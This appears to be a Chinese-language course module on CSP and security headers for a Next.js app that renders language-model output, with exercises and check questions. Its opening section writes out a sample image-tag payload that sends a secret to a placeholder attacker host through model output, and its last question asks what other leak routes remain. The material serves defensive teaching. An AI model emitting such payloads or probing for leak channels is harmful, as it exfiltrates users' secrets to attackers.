# 19b CSP 与安全响应头

> 代码：`apps/web/proxy.ts`（每个页面一个新 nonce 的 CSP）、`apps/web/next.config.ts`（不随请求变化的安全响应头）。
> 测试：`e2e/auth.spec.ts`（响应头）、`e2e/product.spec.ts`（每个流程结束时检查 0 个 CSP 违规）。
> 实验脚本：`19b_csp.py`（复用 18d 的攻击表）。结果见 `docs/notes.md` §2。

## 需要掌握的

- **CSP（Content Security Policy，内容安全策略）是浏览器执行的白名单**：脚本、样式、图片、连接能从哪里来。
  渲染器出了漏洞、模型输出里混进了 `<img src="https://攻击者/?q=机密">`，浏览器也不去请求
- **纵深防御（defense in depth）**：18d 靠渲染配置（不渲染 HTML、不加载图片）挡住了攻击；CSP 是第二层，前一层失守时还在
- **nonce**：每个页面随机生成一次，写进 CSP 头，也写进 Next 自己的 `<script nonce=...>`；注入的脚本猜不到这个值，不能执行。
  所以页面必须是动态渲染（构建时生成的静态页拿不到每次请求的 nonce）
- **`'strict-dynamic'`**：带 nonce 的脚本再加载的脚本也被信任，不用把每个脚本文件的地址列进白名单
- **几个容易忽略的指令**：`img-src 'self'`（不放 `data:` 和外站）、`frame-ancestors 'none'`（不许被别的网站嵌进 iframe，防点击劫持）、
  `form-action 'self'`（表单只能提交到本站——**也管提交之后的重定向**）、`base-uri 'self'`、`object-src 'none'`
- **`upgrade-insecure-requests` 只在 https 下加**：http 下它会把本站自己的 http 地址改成 https，页面直接坏掉
- **CSP 管不到的**：用户点击一个带机密的外链（跳转不受 CSP 限制）；模型说错话；后端的越权

## 不需要关心的

- CSP 违规报告的收集（`report-to`）和 Report-Only 灰度
- HSTS：只在 https 下有意义，由前面做 TLS 终止的反向代理加

## 练习

1. 在 proxy 里生成 nonce、设 CSP（请求头给 Next、响应头给浏览器）；next.config 里加 nosniff、Referrer-Policy、Permissions-Policy 等
2. 端到端测试：每个页面的 nonce 不同、HTML 里的 script 带这个 nonce；全部用户流程跑完 0 个 CSP 违规
3. 把渲染器换回两个库的默认配置，用 18d 的攻击表复测：攻击者还能收到请求吗？浏览器拦下了什么？

## 提示

- Next 装好后自带文档：`node_modules/next/dist/docs/app/guides/content-security-policy.md`
- 浏览器里监听 `securitypolicyviolation` 事件，可以拿到被拦下的指令和地址

## 讲给我听（检查题）

1. 18d 已经把图片外带挡住了，为什么还要 CSP？两者分别在哪一层起作用？
2. nonce 为什么每个页面都要换？为什么静态页面用不了 nonce？
3. 加上 CSP 后"退出登录"不能用了，原因是什么？为什么 19a 的测试没发现这个问题？
4. 有了 `img-src 'self'`，模型输出还有什么办法把机密带出去？
